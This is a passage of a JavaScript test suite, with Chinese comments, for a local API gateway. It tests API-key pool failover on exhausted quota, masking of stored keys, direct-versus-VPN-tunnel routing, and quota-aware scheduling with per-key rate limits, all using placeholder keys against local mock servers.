    assert.strictEqual(legacyCfg.apiKeys.length, 1);
    assert.strictEqual(legacyCfg.apiKeys[0].apiKey, 'demo-legacy-single-001');
    assert.strictEqual(legacyCfg.activeApiKeys.length, 1);
    assert.strictEqual(legacyCfg.activeApiKeys[0].priority, 1);

    // 2. readPanel 永不泄露明文凭据，提供掩码与启停数量
    const view1 = configAdmin.readPanel({ packageRoot: pkgDir, dataPath: dataDir });
    const serializedView1 = JSON.stringify(view1);
    assert.ok(!serializedView1.includes('demo-legacy-single-001'), 'readPanel 不得返回明文 apiKey');
    assert.ok(!serializedView1.includes('vpn-secret-password'), 'readPanel 不得返回明文 password');
    assert.strictEqual(view1.hasPassword, true);
    assert.strictEqual(view1.hasApiKey, true);
    assert.strictEqual(view1.activeApiKeyCount, 1);
    assert.strictEqual(view1.directFirst, true);
    assert.strictEqual(view1.apiKeys.length, 1);
    assert.strictEqual(view1.apiKeys[0].maskedKey, maskApiKey('demo-legacy-single-001'));
    assert.strictEqual(view1.apiKeys[0].hasKey, true);

    // 3. savePanel：添加多把 Key、禁用中间项、关闭 directFirst
    const save1 = configAdmin.savePanel({ packageRoot: pkgDir, dataPath: dataDir }, {
      directFirst: false,
      apiKeys: [
        { id: 'k-main', label: '主力账号', apiKey: 'demo-key-alpha-1111', enabled: true },
        { id: 'k-paused', label: '暂停账号', apiKey: 'demo-key-beta-2222', enabled: false },
        { id: 'k-backup', label: '备用账号', apiKey: 'demo-key-gamma-3333', enabled: true },
      ],
    });
    assert.strictEqual(save1.ok, true, `首次保存多 Key 应成功: ${JSON.stringify(save1.errors)}`);

    // 4. 调序 + 改备注 + 启用，但 apiKey 留空 -> 按 id 保留原明文 Key，同时密码不受影响
    const save2 = configAdmin.savePanel({ packageRoot: pkgDir, dataPath: dataDir }, {
      apiKeys: [
        { id: 'k-backup', label: '升为主力', apiKey: '', enabled: true },
        { id: 'k-main', label: '降为备用', apiKey: '', enabled: true },
        { id: 'k-paused', label: '仍暂停', apiKey: '', enabled: false },
      ],
    });
    assert.strictEqual(save2.ok, true, `留空 Key 调序保存应成功: ${JSON.stringify(save2.errors)}`);
    const reloaded = loadConfig({ packageRoot: pkgDir, dataPath: dataDir, logger: () => {} });
    assert.strictEqual(reloaded.password, 'vpn-secret-password', 'VPN 密码保持单填且不受 API 池编辑影响');
    assert.strictEqual(reloaded.tunnel.directFirst, false);
    assert.deepStrictEqual(
      reloaded.activeApiKeys.map((k) => [k.id, k.label, k.apiKey, k.priority]),
      [
        ['k-backup', '升为主力', 'demo-key-gamma-3333', 1],
        ['k-main', '降为备用', 'demo-key-alpha-1111', 2],
      ],
    );
    assert.strictEqual(reloaded.apiKey, 'demo-key-gamma-3333', '兼容主 apiKey 同步指向当前 #1 启用项');

    // 5. 新增项缺 Key 必须报错且拒绝落盘
    const saveBad = configAdmin.savePanel({ packageRoot: pkgDir, dataPath: dataDir }, {
      apiKeys: [{ id: 'k-new-empty', label: '空项', apiKey: '', enabled: true }],
    });
    assert.strictEqual(saveBad.ok, false);
    assert.ok(saveBad.errors.some((e) => e.includes('缺少 API Key')));

    // 6. 全部禁用时 activeApiKeys 为空且给出明确告警
    const saveAllDisabled = configAdmin.savePanel({ packageRoot: pkgDir, dataPath: dataDir }, {
      apiKeys: [{ id: 'k-backup', label: '已停用', apiKey: '', enabled: false }],
    });
    assert.strictEqual(saveAllDisabled.ok, true);
    const disabledCfg = loadConfig({ packageRoot: pkgDir, dataPath: dataDir, logger: () => {} });
    assert.strictEqual(disabledCfg.activeApiKeys.length, 0);
    assert.ok(disabledCfg.warnings.some((w) => w.includes('禁用')));
    assert.deepStrictEqual(getActiveApiKeys({ apiKeys: normalizeApiKeys(['dup-1', 'dup-1']) }).length, 1, '重复 Key 自动去重');
  });

  await suite('多后端 API Key 额度用尽无状态优先级轮询与非额度错误透传', async () => {
    // A. isQuotaExhausted / isCapacityFailure 严格边界判定
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 429, bodyText: JSON.stringify({ error: { code: 'insufficient_quota', message: 'You exceeded your current quota' } }) }), true);
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 402, bodyText: JSON.stringify({ error: { message: '账户余额不足，请充值' } }) }), true);
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 403, bodyText: JSON.stringify({ error: { code: 'quota_exceeded', message: '今日额度已用尽' } }) }), true);
    assert.strictEqual(retryLib.isCapacityFailure({ status: 429, bodyText: JSON.stringify({ error: { code: 'insufficient_quota', message: 'quota exhausted' } }) }), false, '额度用尽不得误走同 Key 冷却重试');

    // 非额度错误不得误判为额度用尽
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 401, bodyText: JSON.stringify({ error: { code: 'invalid_api_key', message: 'Invalid API key' } }) }), false);
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 400, bodyText: JSON.stringify({ error: { code: 'invalid_request_error', message: 'bad param' } }) }), false);
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 403, bodyText: JSON.stringify({ error: { code: 'permission_denied', message: 'model forbidden' } }) }), false);
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 404, bodyText: JSON.stringify({ error: { code: 'model_not_found', message: 'not found' } }) }), false);
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 500, bodyText: JSON.stringify({ error: { message: 'internal server error' } }) }), false);
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 429, bodyText: JSON.stringify({ error: { code: 'rate_limit_exceeded', message: 'Too many requests, retry after 1s' } }) }), false);
    assert.strictEqual(retryLib.isCapacityFailure({ status: 429, bodyText: JSON.stringify({ error: { code: 'rate_limit_exceeded', message: 'Too many requests, retry after 1s' } }) }), true);
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 429, bodyText: JSON.stringify({ error: { type: 'upstream_client_error_circuit_open', code: 'circuit.open', retry_after_seconds: 10 } }) }), false);
    assert.strictEqual(retryLib.isQuotaExhausted({ status: 403, bodyText: '<html><body>quota exceeded</body></html>' }), false);

    // B. 端到端网关测试：无状态按优先级轮询、跳过停用项、全部耗尽返回、非额度不切 Key
    const authLog = [];
    let mode = 'failover_to_3';
    let rateLimitHits = 0;
    const upServer = http.createServer((req, res) => {
      let raw = '';
      req.on('data', (c) => { raw += c; });
      req.on('end', () => {
        const url = (req.url || '/').split('?')[0];
        if (url === '/v1/models') {
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ data: [{ id: 'm-test' }] }));
          return;
        }
        const auth = req.headers.authorization || '';
        authLog.push(auth);
        if (mode === 'failover_to_3') {
          if (auth === 'Bearer pool-key-1') {
            res.writeHead(429, { 'content-type': 'application/json' });
            res.end(JSON.stringify({ error: { code: 'insufficient_quota', message: 'You exceeded your current quota' } }));
            return;
          }
          if (auth === 'Bearer pool-key-3') {
            res.writeHead(402, { 'content-type': 'application/json' });
            res.end(JSON.stringify({ error: { message: '今日额度已用尽' } }));
            return;
          }
          if (auth === 'Bearer pool-key-4') {
            res.writeHead(200, { 'content-type': 'application/json' });
            res.end(JSON.stringify({ ok: true, used: auth }));
            return;
          }
        } else if (mode === 'key1_recovered') {
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ ok: true, used: auth }));
          return;
        } else if (mode === 'all_exhausted') {
          res.writeHead(429, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { code: 'quota_exhausted', message: `账号 ${auth} 额度已用尽` } }));
          return;
        } else if (mode === 'non_quota_401') {
          res.writeHead(401, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { code: 'invalid_api_key', message: 'Invalid API key' } }));
          return;
        } else if (mode === 'non_quota_400') {
          res.writeHead(400, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { code: 'invalid_request_error', message: 'bad request param' } }));
          return;
        } else if (mode === 'non_quota_403') {
          res.writeHead(403, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { code: 'permission_denied', message: 'model not allowed' } }));
          return;
        } else if (mode === 'non_quota_500') {
          res.writeHead(500, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ error: { message: 'backend crash' } }));
          return;
        } else if (mode === 'rate_limit_429') {
          rateLimitHits += 1;
          if (rateLimitHits === 1) {
            res.writeHead(429, { 'content-type': 'application/json' });
            res.end(JSON.stringify({ error: { code: 'rate_limit_exceeded', message: 'Too many requests', retry_after_seconds: 0.25 } }));
            return;
          }
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ ok: true, used: auth }));
          return;
        }
        res.writeHead(500, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ error: { message: `unexpected ${mode} ${auth}` } }));
      });
    });
    await new Promise((r) => upServer.listen(0, '127.0.0.1', r));
    const upPort = upServer.address().port;

    let currentCfg = baseConfig({
      baseUrl: `http://127.0.0.1:${upPort}/v1`,
      quota: { enabled: false },
      apiKeys: [
        { id: 'a1', label: '主力', apiKey: 'pool-key-1', enabled: true },
        { id: 'a2', label: '停用', apiKey: 'pool-key-2', enabled: false },
        { id: 'a3', label: '备1', apiKey: 'pool-key-3', enabled: true },
        { id: 'a4', label: '备2', apiKey: 'pool-key-4', enabled: true },
      ],
    });
    const gw = createGateway({ getConfig: () => currentCfg, log: () => {}, tunnel: stubTunnel(false) });
    await gw.listen([0]);
    try {
      // 场景 1: #1 429 额度用尽 -> 跳过停用的 #2 -> #3 402 余额不足 -> #4 成功
      const r1 = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-test', messages: [] } });
      assert.strictEqual(r1.status, 200);
      assert.strictEqual(JSON.parse(r1.text).used, 'Bearer pool-key-4');
      assert.deepStrictEqual(authLog, ['Bearer pool-key-1', 'Bearer pool-key-3', 'Bearer pool-key-4']);
      assert.strictEqual(gw.stats.apiKeyFailovers, 2);
      assert.strictEqual(gw.statusSnapshot().apiPool.active, 3);
      assert.strictEqual(gw.statusSnapshot().apiPool.total, 4);
      assert.strictEqual(gw.statusSnapshot().lastRequest.apiKeyFailovers, 2);

      // 场景 2: 无状态验证——下一次请求必须重新从 #1 开始（#1 恢复后一次命中）
      authLog.length = 0;
      mode = 'key1_recovered';
      const r2 = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-test', messages: [] } });
      assert.strictEqual(r2.status, 200);
      assert.strictEqual(JSON.parse(r2.text).used, 'Bearer pool-key-1');
      assert.deepStrictEqual(authLog, ['Bearer pool-key-1'], '无状态轮询：每次新请求均应从最高优先级 #1 开始');

      // 场景 3: 全部启用 Key 额度用尽 -> 依次试完后原样返回最后的额度用尽错误
      authLog.length = 0;
      mode = 'all_exhausted';
      const r3 = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-test', messages: [] } });
      assert.strictEqual(r3.status, 429);
      assert.ok(r3.text.includes('Bearer pool-key-4'));
      assert.deepStrictEqual(authLog, ['Bearer pool-key-1', 'Bearer pool-key-3', 'Bearer pool-key-4']);
      assert.strictEqual(gw.stats.apiPoolExhausted, 1);
      assert.strictEqual(gw.statusSnapshot().lastRequest.apiPoolExhausted, true);

      // 场景 4: 非额度错误（401/400/403/500）绝不切 Key，原样返回
      for (const [m, expectedStatus] of [['non_quota_401', 401], ['non_quota_400', 400], ['non_quota_403', 403], ['non_quota_500', 500]]) {
        authLog.length = 0;
        mode = m;
        const rn = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-test', messages: [] } });
        assert.strictEqual(rn.status, expectedStatus, `${m} 应原样返回 ${expectedStatus}`);
        assert.deepStrictEqual(authLog, ['Bearer pool-key-1'], `${m} 不得切换下一把 API Key`);
      }

      // 场景 5: 普通 429 限流不切 Key，保持 #1 冷却重试
      authLog.length = 0;
      rateLimitHits = 0;
      mode = 'rate_limit_429';
      const rRate = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-test', messages: [] } });
      assert.strictEqual(rRate.status, 200);
      assert.deepStrictEqual(authLog, ['Bearer pool-key-1', 'Bearer pool-key-1'], '普通 429 限流应保持同一 Key 重试而不切 Key');

      // 场景 6: 全部 Key 停用时返回 401 清晰提示
      currentCfg = baseConfig({
        baseUrl: `http://127.0.0.1:${upPort}/v1`,
        apiKeys: [{ id: 'only-off', label: '已停用', apiKey: 'pool-key-1', enabled: false }],
      });
      const rOff = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-test', messages: [] } });
      assert.strictEqual(rOff.status, 401);
      assert.ok(rOff.text.includes('均已禁用'));
    } finally {
      gw.close();
      upServer.close();
    }
  });

  await suite('选路规则: directFirst 直连优先、不可用切专属 VPN 与强制专属 VPN 模式', async () => {
    let modelsMode = 'ok';
    let modelsHits = 0;
    const upServer = http.createServer((req, res) => {
      let raw = '';
      req.on('data', (c) => { raw += c; });
      req.on('end', () => {
        const url = (req.url || '/').split('?')[0];
        if (url === '/v1/models') {
          modelsHits += 1;
          if (modelsMode === 'off_campus') {
            res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
            res.end('<!DOCTYPE html><html><head><title>统一身份认证</title></head><body>请先登录，本系统仅限校内访问</body></html>');
            return;
          }
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ data: [{ id: 'm-route' }] }));
          return;
        }
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ ok: true }));
      });
    });
    await new Promise((r) => upServer.listen(0, '127.0.0.1', r));
    const upPort = upServer.address().port;

    const makeCountingTunnel = () => {
      let ensureCalls = 0;
      let lastReason = '';
      let isReady = false;
      return {
        get ensureCalls() { return ensureCalls; },
        get lastReason() { return lastReason; },
        ready: () => isReady,
        touch: () => {},
        ensureReady: async (reason = '') => { ensureCalls += 1; lastReason = reason; isReady = true; return true; },
        stop: async () => { isReady = false; return true; },
        status: () => ({ state: isReady ? 'ready' : 'stopped', pid: null, idleTimeoutMs: 1200000, external: false, lastError: '' }),
      };
    };

    try {
      // 场景 A: directFirst=true 且直连测试可用 -> 优先直连，绝不启动 VPN 隧道
      modelsMode = 'ok';
      modelsHits = 0;
      const tunA = makeCountingTunnel();
      const cfgA = baseConfig({
        baseUrl: `http://127.0.0.1:${upPort}/v1`,
        tunnel: { enabled: true, directFirst: true, exePath: 'bin/zju-connect.exe', httpBind: '127.0.0.1:11081', idleTimeoutMs: 120000, startTimeoutMs: 3000 },
        vpnInterface: { bindEnabled: false, namePattern: '', cidrs: [], localAddress: '' },
      });
      const gwA = createGateway({ getConfig: () => cfgA, log: () => {}, tunnel: tunA });
      await gwA.listen([0]);
      const resA = await request(gwA.stats.port, { path: '/v1/chat/completions', body: { model: 'm-route', messages: [] } });
      assert.strictEqual(resA.status, 200);
      assert.strictEqual(modelsHits, 1, 'directFirst=true 应先做直连测试');
      assert.strictEqual(tunA.ensureCalls, 0, '直连可用时不得启动专属 VPN 隧道');
      assert.strictEqual(gwA.stats.lastRoute, 'direct');
      assert.strictEqual(gwA.stats.lastProbe.directUsable, true);
      gwA.close();

      // 场景 B: directFirst=true 且直连测试不可用（校外登录页）-> 自动切专属 VPN 隧道
      modelsMode = 'off_campus';
      modelsHits = 0;
      const tunB = makeCountingTunnel();
      const cfgB = baseConfig({
        baseUrl: `http://127.0.0.1:${upPort}/v1`,
        tunnel: { enabled: true, directFirst: true, exePath: 'bin/zju-connect.exe', httpBind: '127.0.0.1:11081', idleTimeoutMs: 120000, startTimeoutMs: 3000 },
        vpnInterface: { bindEnabled: false, namePattern: '', cidrs: [], localAddress: '' },
      });
      const gwB = createGateway({ getConfig: () => cfgB, log: () => {}, tunnel: tunB });
      await gwB.listen([0]);
      const resB = await request(gwB.stats.port, { path: '/v1/chat/completions', body: { model: 'm-route', messages: [] } });
      assert.strictEqual(resB.status, 200);
      assert.strictEqual(modelsHits, 1);
      assert.strictEqual(tunB.ensureCalls, 1, '直连不可用时应自动拉起专属 VPN 隧道');
      assert.strictEqual(gwB.stats.lastRoute, 'tunnel');
      assert.strictEqual(gwB.stats.lastProbe.directUsable, false);
      gwB.close();

      // 场景 C: directFirst=false -> 即使直连健康也跳过直连探测，强制走专属 VPN 隧道
      modelsMode = 'ok';
      modelsHits = 0;
      const tunC = makeCountingTunnel();
      const cfgC = baseConfig({
        baseUrl: `http://127.0.0.1:${upPort}/v1`,
        tunnel: { enabled: true, directFirst: false, exePath: 'bin/zju-connect.exe', httpBind: '127.0.0.1:11081', idleTimeoutMs: 120000, startTimeoutMs: 3000 },
        vpnInterface: { bindEnabled: false, namePattern: '', cidrs: [], localAddress: '' },
      });
      const gwC = createGateway({ getConfig: () => cfgC, log: () => {}, tunnel: tunC });
      await gwC.listen([0]);
      const resC = await request(gwC.stats.port, { path: '/v1/chat/completions', body: { model: 'm-route', messages: [] } });
      assert.strictEqual(resC.status, 200);
      assert.strictEqual(modelsHits, 0, 'directFirst=false 时应跳过直连测试');
      assert.strictEqual(tunC.ensureCalls, 1);
      assert.strictEqual(tunC.lastReason, 'rule:tunnel-only');
      assert.strictEqual(gwC.stats.lastRoute, 'tunnel');
      assert.strictEqual(gwC.statusSnapshot().directFirst, false);
      gwC.close();
    } finally {
      upServer.close();
    }
  });

  await suite('v1.8.0: lib/quota.js 解析、缓存去重、重置复活与 daily_first/priority/RPM分流策略', async () => {
    // 1) PostgreSQL 格式时间与 1 CNY = 100 算力值换算
    const resetInfo = quotaLib.parseResetAt('2026-12-15 15:56:41.984+00');
    assert.strictEqual(resetInfo.resetAtMs, Date.parse('2026-12-15T15:56:41.984Z'));
    const parsed = quotaLib.parseMePayload({
      budget_max: 20,
      budget_spent: 11.318,
      wallet_granted: 10,
      wallet_spent: 5,
      wallet_balance: 5,
      total_remaining: 13.682,
      budget_period: 'daily',
      budget_reset_at: '2026-12-15 15:56:41.984+00',
      billing_currency: 'CNY',
    });
    assert.ok(parsed);
    assert.strictEqual(parsed.dailyMaxPoints, 2000);
    assert.strictEqual(parsed.dailyRemainingPoints, 868.2);
    assert.strictEqual(parsed.walletBalancePoints, 500);
    assert.strictEqual(parsed.totalRemainingPoints, 1368.2);
    assert.strictEqual(parsed.dailyRemainingPct, 43.41);

    // 2) 虚拟时钟测试：60s 缓存 + singleflight 去重 + 越过重置时间自动复活
    let clock = Date.parse('2026-12-15T10:00:00.000Z');
    const resetIso = '2026-12-15 10:05:00.000+00';
    let fetchCount = 0;
    const fakeResponses = {
      k1: { budget_max: 10, budget_spent: 10, wallet_balance: 5, total_remaining: 5, budget_reset_at: resetIso }, // wallet_only
      k2: { budget_max: 10, budget_spent: 2, wallet_balance: 0, total_remaining: 8, budget_reset_at: resetIso },  // daily
      k3: { budget_max: 10, budget_spent: 4, wallet_balance: 0, total_remaining: 6, budget_reset_at: resetIso },  // daily
      k4: { budget_max: 10, budget_spent: 10, wallet_balance: 0, total_remaining: 0, budget_reset_at: resetIso }, // exhausted
    };
    const keys = [
      { id: 'k1', label: 'A-仅临时', apiKey: 'sk-test-k1-aaaa', enabled: true, priority: 1 },
      { id: 'k2', label: 'B-周期1', apiKey: 'sk-test-k2-bbbb', enabled: true, priority: 2 },
      { id: 'k3', label: 'C-周期2', apiKey: 'sk-test-k3-cccc', enabled: true, priority: 3 },
      { id: 'k4', label: 'D-已耗尽', apiKey: 'sk-test-k4-dddd', enabled: true, priority: 4 },
    ];
    let strategy = 'daily_first';
    let overflowOnRpm = false;
    const qm = quotaLib.createQuotaManager({
      getConfig: () => ({
        apiKeys: keys,
        quota: { enabled: true, strategy, overflowOnRpm, cacheMs: 60000, timeoutMs: 2000 },
      }),
      now: () => clock,
      fetchQuota: async (entry) => {
        fetchCount += 1;
        await new Promise((r) => setTimeout(r, 15));
        return { ok: true, status: 200, error: '', quota: quotaLib.parseMePayload(fakeResponses[entry.id]) };
      },
      log: () => {},
    });

    // singleflight 并发去重
    const [f1, f2] = await Promise.all([qm.fetchKey(keys[0]), qm.fetchKey(keys[0])]);
    assert.strictEqual(fetchCount, 1, '同 Key 并发抓取必须 singleflight 去重');
    assert.strictEqual(f1.quota.walletBalancePoints, 500);
    assert.strictEqual(f2.quota.walletBalancePoints, 500);

    // TTL 内命中缓存不再抓取
    clock += 30_000;
    await qm.fetchKey(keys[0]);
    assert.strictEqual(fetchCount, 1, '60s 缓存期内应直接命中缓存');

    await qm.refreshAll({ force: false });
    assert.strictEqual(fetchCount, 4);

    // daily_first: 先消耗周期额度 (k2, k3)，再动用临时额度 (k1)，跳过已耗尽 (k4)
    const dfRes = qm.selectCandidates(keys);
    assert.deepStrictEqual(dfRes.candidates.map((k) => k.id), ['k2', 'k3', 'k1']);
    assert.deepStrictEqual(dfRes.skippedExhausted.map((k) => k.id), ['k4']);
    assert.strictEqual(dfRes.allExhausted, false);

    // priority: 按列表优先级依次消耗非耗尽号 (k1, k2, k3)，跳过已耗尽 (k4)
    strategy = 'priority';
    const prRes = qm.selectCandidates(keys);
    assert.deepStrictEqual(prRes.candidates.map((k) => k.id), ['k1', 'k2', 'k3']);
    assert.deepStrictEqual(prRes.skippedExhausted.map((k) => k.id), ['k4']);

    // 全部已耗尽时仍保留原始顺序兜底，以便上游返回真实错误或充值后自动恢复
    const allExRes = qm.selectCandidates([keys[3]]);
    assert.strictEqual(allExRes.allExhausted, true);
    assert.deepStrictEqual(allExRes.candidates.map((k) => k.id), ['k4']);

    // overflowOnRpm=false（默认）: 即使 k2 满载，daily_first 仍坚持首选 k2
    strategy = 'daily_first';
    overflowOnRpm = false;
    const pacerMap = {
      k2: { rpm: 28, admitted: 28, waiting: 1, saturated: true },
      k3: { rpm: 28, admitted: 0, waiting: 0, saturated: false },
      k1: { rpm: 28, admitted: 0, waiting: 0, saturated: false },
    };
    assert.deepStrictEqual(
      qm.selectCandidates(keys, { getPacerState: (id) => pacerMap[id] }).candidates.map((k) => k.id),
      ['k2', 'k3', 'k1'],
      'overflowOnRpm=false 时不得分流'
    );

    // overflowOnRpm=true: 同层（daily -> daily）k2 满载时分流至空闲的 k3
    overflowOnRpm = true;
    assert.deepStrictEqual(
      qm.selectCandidates(keys, { getPacerState: (id) => pacerMap[id] }).candidates.map((k) => k.id),
      ['k3', 'k2', 'k1'],
      'overflowOnRpm=true 时应在同额度层级内分流至空闲号'
    );

    // 同层保护：仅剩 k2 一把 daily 号满载时，绝不为了分流提前动用仅临时额度的 k1
    const twoKeys = [keys[0], keys[1]]; // k1(wallet_only), k2(daily 满载)
    assert.deepStrictEqual(
      qm.selectCandidates(twoKeys, { getPacerState: (id) => pacerMap[id] }).candidates.map((k) => k.id),
      ['k2', 'k1'],
      '不得跨层级提前动用临时额度'
    );
    // 被动耗尽标记与越过 budget_reset_at 自动复活
    qm.markExhausted(keys[1], { status: 429, reason: 'test' });
    assert.strictEqual(qm.classifyKey(keys[1]).state, 'exhausted');
    clock = Date.parse('2026-12-15T10:06:00.000Z'); // 越过 10:05:00 重置点
    assert.strictEqual(qm.classifyKey(keys[3]).state, 'unknown', '越过重置时间后原耗尽 Key 应自动复活待查');
    assert.strictEqual(qm.classifyKey(keys[1]).state, 'unknown', '越过重置时间后被动冷却应解除');
  });

  await suite('v1.8.0: 网关 /quota 端点、每 Key 独立 RPM 窗口与智能调度集成', async () => {
    const chatAuthLog = [];
    const resetFuture = new Date(Date.now() + 3600_000).toISOString();
    const meByKey = {
      'Bearer sk-int-key-1-secret': { budget_max: 10, budget_spent: 10, wallet_balance: 3, total_remaining: 3, budget_reset_at: resetFuture },
      'Bearer sk-int-key-2-secret': { budget_max: 10, budget_spent: 2, wallet_balance: 0, total_remaining: 8, budget_reset_at: resetFuture },
      'Bearer sk-int-key-3-secret': { budget_max: 10, budget_spent: 1, wallet_balance: 0, total_remaining: 9, budget_reset_at: resetFuture },
    };
    const upServer = http.createServer((req, res) => {
      let body = '';
      req.on('data', (c) => { body += c; });
      req.on('end', () => {
        const url = (req.url || '/').split('?')[0];
        const auth = req.headers.authorization || '';
        if (url === '/v1/models') {
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ data: [{ id: 'm-quota' }] }));
          return;
        }
        if (url === '/v1/me') {
          const payload = meByKey[auth];
          if (!payload) {
            res.writeHead(401, { 'content-type': 'application/json' });
            res.end(JSON.stringify({ error: { message: 'invalid key' } }));
            return;
          }
          res.writeHead(200, { 'content-type': 'application/json' });
          res.end(JSON.stringify({ ...payload, budget_period: 'daily', billing_currency: 'CNY' }));
          return;
        }
        chatAuthLog.push(auth);
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ ok: true, used: auth }));
      });
    });
    await new Promise((r) => upServer.listen(0, '127.0.0.1', r));
    const upPort = upServer.address().port;

    let currentCfg = baseConfig({
      baseUrl: `http://127.0.0.1:${upPort}/v1`,
      rateLimit: { rpm: 2, windowMs: 400 },
      quota: { enabled: true, strategy: 'daily_first', overflowOnRpm: false, cacheMs: 60000, timeoutMs: 2000 },
      apiKeys: [
        { id: 'k1', label: '号1-仅临时', apiKey: 'sk-int-key-1-secret', enabled: true },
        { id: 'k2', label: '号2-有周期', apiKey: 'sk-int-key-2-secret', enabled: true },
        { id: 'k3', label: '号3-停用', apiKey: 'sk-int-key-3-secret', enabled: false },
      ],
    });
    const gw = createGateway({ getConfig: () => currentCfg, log: () => {}, tunnel: stubTunnel(false) });
    await gw.listen([0]);
    try {
      // 1) GET /quota?refresh=1 脱敏与聚合核验
      const qRes = await request(gw.stats.port, { method: 'GET', path: '/quota?refresh=1' });
      assert.strictEqual(qRes.status, 200);
      assert.ok(!qRes.text.includes('sk-int-key-1-secret'), '/quota 严禁泄漏 API Key 明文');
      assert.ok(!qRes.text.includes('sk-int-key-2-secret'), '/quota 严禁泄漏 API Key 明文');
      const qJson = JSON.parse(qRes.text);
      assert.strictEqual(qJson.summary.knownKeys, 2);
      assert.strictEqual(qJson.summary.dailyRemainingPoints, 800);
      assert.strictEqual(qJson.summary.walletBalancePoints, 300);
      assert.strictEqual(qJson.summary.totalRemainingPoints, 1100);
      assert.strictEqual(qJson.summary.availableDailyKeys, 1);
      assert.strictEqual(qJson.summary.availableWalletKeys, 1);

      // 2) 默认 daily_first 主动选中号2（周期可用），不动号1的临时额度
      chatAuthLog.length = 0;
      const rDaily = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-quota', messages: [] } });
      assert.strictEqual(rDaily.status, 200);
      assert.deepStrictEqual(chatAuthLog, ['Bearer sk-int-key-2-secret']);

      // 3) 切换为 priority 后主动选中号1
      currentCfg = { ...currentCfg, quota: { ...currentCfg.quota, strategy: 'priority' } };
      chatAuthLog.length = 0;
      const rPrio = await request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-quota', messages: [] } });
      assert.strictEqual(rPrio.status, 200);
      assert.deepStrictEqual(chatAuthLog, ['Bearer sk-int-key-1-secret']);

      // 4) 同层多号独立 RPM 窗口与 overflowOnRpm 开关对比
      currentCfg = {
        ...currentCfg,
        quota: { ...currentCfg.quota, strategy: 'daily_first', overflowOnRpm: false },
        apiKeys: [
          { id: 'k2', label: '号2-周期', apiKey: 'sk-int-key-2-secret', enabled: true },
          { id: 'k3', label: '号3-周期', apiKey: 'sk-int-key-3-secret', enabled: true },
        ],
      };
      await request(gw.stats.port, { method: 'GET', path: '/quota?refresh=1' });
      await new Promise((r) => setTimeout(r, 420)); // 等待上个 400ms 窗口清空
      chatAuthLog.length = 0;
      // overflowOnRpm=false: 3 个请求全部落到 k2，不触发分流
      await Promise.all([
        request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-quota', messages: [] } }),
        request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-quota', messages: [] } }),
        request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-quota', messages: [] } }),
      ]);
      assert.deepStrictEqual(chatAuthLog, ['Bearer sk-int-key-2-secret', 'Bearer sk-int-key-2-secret', 'Bearer sk-int-key-2-secret']);
      assert.strictEqual(gw.statusSnapshot().counters.rpmOverflows, 0);

      // overflowOnRpm=true: 前 2 个打在 k2，第 3 个立即分流至同层空闲的 k3
      await new Promise((r) => setTimeout(r, 450));
      currentCfg = { ...currentCfg, quota: { ...currentCfg.quota, overflowOnRpm: true } };
      chatAuthLog.length = 0;
      const startMs = Date.now();
      await Promise.all([
        request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-quota', messages: [] } }),
        request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-quota', messages: [] } }),
        request(gw.stats.port, { path: '/v1/chat/completions', body: { model: 'm-quota', messages: [] } }),
      ]);
      const elapsed = Date.now() - startMs;
      assert.ok(elapsed < 350, `开启 RPM 分流后 3 个并发应利用双号独立窗口立即完成，实际耗时 ${elapsed}ms`);
      assert.ok(chatAuthLog.includes('Bearer sk-int-key-2-secret') && chatAuthLog.includes('Bearer sk-int-key-3-secret'));
      assert.ok(gw.statusSnapshot().counters.rpmOverflows >= 1, '应记录至少 1 次 RPM 拥塞分流');
      assert.strictEqual(gw.statusSnapshot().rateLimit.totalCapacityRpm, 4, '总 RPM 应为单 Key(2) × 2 个启用 Key');
    } finally {
      gw.close();
      upServer.close();
    }
  });

  await suite('v1.8.0: 配置面板策略/开关持久化、quota IPC 与浮卡额度摘要行', async () => {
    const admin = require(path.join(root, 'lib/config-admin.js'));
    const dataDir = tempDir('quota-admin');
    const initView = admin.readPanel({ packageRoot: root, dataPath: dataDir });
    assert.strictEqual(initView.quotaStrategy, 'daily_first', '默认策略应为 daily_first');
    assert.strictEqual(initView.rpmOverflowEnabled, false, '默认 RPM 拥塞分流开关应关闭');

    const badSave = admin.savePanel({ packageRoot: root, dataPath: dataDir }, { quotaStrategy: 'invalid_mode' });
    assert.strictEqual(badSave.ok, false);

    const okSave = admin.savePanel({ packageRoot: root, dataPath: dataDir }, {
      quotaStrategy: 'priority',
      rpmOverflowEnabled: true,
